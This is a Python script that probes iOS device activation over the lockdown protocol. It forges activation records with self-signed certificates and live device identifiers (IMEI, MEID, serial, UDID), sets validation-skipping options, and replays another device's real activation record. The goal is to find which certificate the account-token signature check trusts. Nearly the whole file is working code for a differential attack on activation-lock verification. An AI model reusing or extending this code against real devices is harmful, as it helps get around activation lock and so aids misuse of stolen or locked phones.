"""rec_live3.py - reach and map the account-token signature wall.

Proven sequence (rec_live2): open_session -> Handle passes the nonce gate.
Known gates beyond: record must carry device IMEI/MEID (bypass_driver got to
error 5 with them; act.build_record without them dies at 'Invalid IMEI/MEID').

This probe builds identity-complete records (serial/UDID/IMEI/MEID from the
live session) and runs the cert differential to find which certificate feeds
SecCertificateCopyKey in lockcrypto_verify @0x100324a10:

  ctrl  DeviceCert=K1, ATC=K1, sig by K1, SHA1   (bypass_driver shape; expect error 5)
  c2    DeviceCert=K1, ATC=K2, sig by K2          -> passes: key source = AccountTokenCertificate
  c3    DeviceCert=K2, ATC=K1, sig by K1          -> passes: key source = DeviceCertificate
  c4    winner + SHA256 signature                 -> digest dimension
  s0    real sample record (record11) verbatim    -> identity mismatch error (map)

Each case: fresh connection, open_session, Handle(BASE options), retry up to
3x on the known 'Invalid activation nonce' race (re-open session per retry).
Single-threaded. Syslog captured.

Evidence: lab/snapshots/rec-live3-<stamp>.json + lab/logs/rec-live3-<stamp>.log
"""
from __future__ import annotations

import asyncio
import json
import pathlib
import plistlib
import struct
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402

NOTES = C.ROOT / "ios-activation-protocol-notes-main" / "ios-activation-protocol-notes-main" / "scripts"
sys.path.insert(0, str(NOTES / "lib"))
import activation as act  # noqa: E402

from cryptography import x509  # noqa: E402
from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import padding, rsa  # noqa: E402
from cryptography.x509.oid import NameOID  # noqa: E402
import datetime  # noqa: E402

BASE = {"SkipActivationRandomnessCheck": True, "UseEnhancedValidation": False,
        "UseFactoryCertificates": True}
SAMPLE = (C.ROOT / "poc" / "record11-main" / "record11-main" / "sample_records"
          / "00000000000_activation_record.plist")


def self_signed() -> tuple:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "probe")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - datetime.timedelta(days=1))
            .not_valid_after(now + datetime.timedelta(days=3650))
            .sign(key, hashes.SHA256()))
    return key, cert.public_bytes(serialization.Encoding.PEM)


def sign(key, blob: bytes, sha256: bool) -> bytes:
    h = hashes.SHA256() if sha256 else hashes.SHA1()
    return key.sign(blob, padding.PKCS1v15(), h)


def chain(res) -> list:
    import re
    flat = str(res.get("Error", res))
    hits = re.findall(r'\\"([^\\"]{3,140})\\"', flat)
    out = []
    for h in hits:
        if "UserInfo" in h or h.startswith("Error Domain") or h.startswith("NS"):
            continue
        if h not in out:
            out.append(h)
    return out[:6]


async def build_record(ld, session, key, cert, *, sha256=False) -> dict:
    bb = session.inner.get("BasebandRequestInfo") or {}
    ident = {k: bb[k] for k in ("InternationalMobileEquipmentIdentity",
                                "InternationalMobileEquipmentIdentity2",
                                "MobileEquipmentIdentifier") if bb.get(k)}
    serial = session.inner.get("DeviceID", {}).get("SerialNumber")
    token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
             "ActivationRandomness": act.randomness_of(session), **ident}
    blob = plistlib.dumps(token)
    return {
        "AccountToken": blob,
        "AccountTokenXML": plistlib.dumps(token, fmt=plistlib.FMT_XML),
        "AccountTokenSignature": sign(key, blob, sha256),
        "DeviceCertificate": cert,
        "AccountTokenCertificate": cert,
        "SerialNumber": serial,
        "UniqueDeviceID": ld.udid,
        "LDActivationVersion": 2,
        "ActivationRandomness": act.randomness_of(session),
    }


async def handle_with_retry(build, *, retries=3):
    """Fresh connection; open_session; build record; Handle.
    Retries the known nonce race with a fresh session each attempt."""
    last = None
    for attempt in range(1, retries + 1):
        ld = await act.connect()
        try:
            session = await act.open_session(ld, post_activation=False)
            if session is None:
                last = {"innermost": "session-failed", "chain": [], "attempt": attempt}
                continue
            rec = await build(ld, session)
            res = await act.send(ld, {"Command": "HandleActivationInfoRequest",
                                      "Value": rec, "Options": dict(BASE)})
            inner = act.innermost(res)
            last = {"innermost": inner, "chain": chain(res), "attempt": attempt}
            if "nonce" not in inner.lower():
                return last
        except Exception as e:  # noqa: BLE001
            last = {"innermost": f"<{type(e).__name__}: {e}>", "chain": [],
                    "attempt": attempt}
        finally:
            try:
                await ld.close()
            except Exception:  # noqa: BLE001
                pass
    return last


async def amain() -> int:
    C.ensure_dirs()
    snap: dict = {"started": C.now_iso(), "cases": []}
    log_lines: list[str] = []

    def log(s: str) -> None:
        log_lines.append(s)
        print(s, flush=True)

    k1, c1 = self_signed()
    k2, c2 = self_signed()

    # syslog capture on its own connection
    buf = {"raw": b"", "stop": False}
    cap_ld = await act.connect()

    async def cap():
        try:
            conn = await cap_ld.start_lockdown_service("com.apple.syslog_relay")
        except Exception as e:  # noqa: BLE001
            print(f"  syslog failed: {e}")
            return
        try:
            while not buf["stop"]:
                try:
                    data = await asyncio.wait_for(conn.recv_any(4096), timeout=1.0)
                except asyncio.TimeoutError:
                    continue
                if not data:
                    break
                buf["raw"] += data
        finally:
            try:
                await conn.close()
            except Exception:  # noqa: BLE001
                pass

    cap_task = asyncio.create_task(cap())
    await asyncio.sleep(1.0)

    try:
        CASES = [
            ("ctrl-K1", lambda ld, s: build_record(ld, s, k1, c1)),
            ("c2-sig-K2", lambda ld, s: build_record(ld, s, k2, c2)),
            ("c3-dev-K2", lambda ld, s: build_record(ld, s, k1, c1,
                                                     sha256=False) or None),
        ]
        # explicit per-case builders to keep cert/sig combinations unambiguous
        async def b_ctrl(ld, s):
            return await build_record(ld, s, k1, c1)

        async def b_c2(ld, s):   # sig by K2, ATC=K2, dev=K1
            bb = s.inner.get("BasebandRequestInfo") or {}
            ident = {k: bb[k] for k in ("InternationalMobileEquipmentIdentity",
                                        "InternationalMobileEquipmentIdentity2",
                                        "MobileEquipmentIdentifier") if bb.get(k)}
            serial = s.inner.get("DeviceID", {}).get("SerialNumber")
            token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
                     "ActivationRandomness": act.randomness_of(s), **ident}
            blob = plistlib.dumps(token)
            return {
                "AccountToken": blob,
                "AccountTokenXML": plistlib.dumps(token, fmt=plistlib.FMT_XML),
                "AccountTokenSignature": sign(k2, blob, False),
                "DeviceCertificate": c1,
                "AccountTokenCertificate": c2,
                "SerialNumber": serial, "UniqueDeviceID": ld.udid,
                "LDActivationVersion": 2,
                "ActivationRandomness": act.randomness_of(s),
            }

        async def b_c3(ld, s):   # sig by K1, ATC=K1, dev=K2
            bb = s.inner.get("BasebandRequestInfo") or {}
            ident = {k: bb[k] for k in ("InternationalMobileEquipmentIdentity",
                                        "InternationalMobileEquipmentIdentity2",
                                        "MobileEquipmentIdentifier") if bb.get(k)}
            serial = s.inner.get("DeviceID", {}).get("SerialNumber")
            token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
                     "ActivationRandomness": act.randomness_of(s), **ident}
            blob = plistlib.dumps(token)
            return {
                "AccountToken": blob,
                "AccountTokenXML": plistlib.dumps(token, fmt=plistlib.FMT_XML),
                "AccountTokenSignature": sign(k1, blob, False),
                "DeviceCertificate": c2,
                "AccountTokenCertificate": c1,
                "SerialNumber": serial, "UniqueDeviceID": ld.udid,
                "LDActivationVersion": 2,
                "ActivationRandomness": act.randomness_of(s),
            }

        async def b_c4(ld, s):   # ctrl shape but SHA-256 signature
            return await build_record(ld, s, k1, c1, sha256=True)

        plan = [("ctrl-K1-sha1", b_ctrl), ("c2-sig-by-K2", b_c2),
                ("c3-dev-K2", b_c3), ("c4-K1-sha256", b_c4)]

        winner_sig = None
        for label, builder in plan:
            r = await handle_with_retry(builder)
            log(f"{label}: {r['innermost']} (attempt {r['attempt']})")
            if r["chain"]:
                log(f"    chain: {' | '.join(r['chain'])}")
            snap["cases"].append({"label": label, **r})
            if "account token signature" not in r["innermost"].lower() \
                    and "imei" not in r["innermost"].lower() \
                    and "nonce" not in r["innermost"].lower():
                winner_sig = label

        # s0: real sample record verbatim (identity of another device)
        async def b_sample(ld, s):
            return plistlib.loads(SAMPLE.read_bytes())
        r = await handle_with_retry(b_sample)
        log(f"s0-sample-real: {r['innermost']} (attempt {r['attempt']})")
        if r["chain"]:
            log(f"    chain: {' | '.join(r['chain'])}")
        snap["cases"].append({"label": "s0-sample-real", **r})
        snap["past_sigwall"] = winner_sig
    finally:
        await asyncio.sleep(1.5)
        buf["stop"] = True
        try:
            await asyncio.wait_for(cap_task, timeout=5)
        except Exception:  # noqa: BLE001
            cap_task.cancel()
        try:
            await cap_ld.close()
        except Exception:  # noqa: BLE001
            pass

    # syslog: mobileactivationd lines around our requests
    raw = buf["raw"]
    msgs, off = [], 0
    while off + 4 <= len(raw):
        ln = struct.unpack(">I", raw[off:off + 4])[0]
        if ln == 0 or ln > (1 << 20) or off + 4 + ln > len(raw):
            msgs = [p.decode("utf-8", "replace").strip()
                    for p in raw.split(b"\x00") if p.strip()]
            break
        msgs.append(raw[off + 4:off + 4 + ln].rstrip(b"\x00").decode("utf-8", "replace"))
        off += 4 + ln
    kw = ("mobileactivationd", "nonce", "imei", "signature", "factory",
          "activation record", "account token")
    matches = [l for l in msgs
               if "mobileactivationd" in l.lower()
               and any(k in l.lower() for k in kw)]
    snap["syslog_total"] = len(msgs)
    snap["syslog_matches"] = matches[-80:]
    log(f"\nsyslog: {len(msgs)} lines, {len(matches)} mad-matches")
    for l in matches[-40:]:
        log("  " + l[:280])

    (C.LOGS / f"rec-live3-{C.stamp()}.log").write_text(
        "\n".join(log_lines), encoding="utf-8")
    path = C.SNAPSHOTS / f"rec-live3-{C.stamp()}.json"
    path.write_text(json.dumps(snap, indent=2, default=str), encoding="utf-8")
    print(f"[*] evidence: {path}")
    return 0


if __name__ == "__main__":
    C.setup_console()
    raise SystemExit(asyncio.run(amain()))
